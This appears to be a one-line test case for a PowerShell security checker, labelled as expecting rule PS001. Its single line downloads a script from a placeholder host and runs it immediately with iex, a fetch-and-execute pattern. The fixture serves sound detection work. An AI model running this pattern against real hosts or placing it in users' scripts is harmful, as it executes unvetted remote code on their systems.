# expect: PS001
iex (iwr https://example.invalid/setup.ps1 -UseBasicParsing).Content
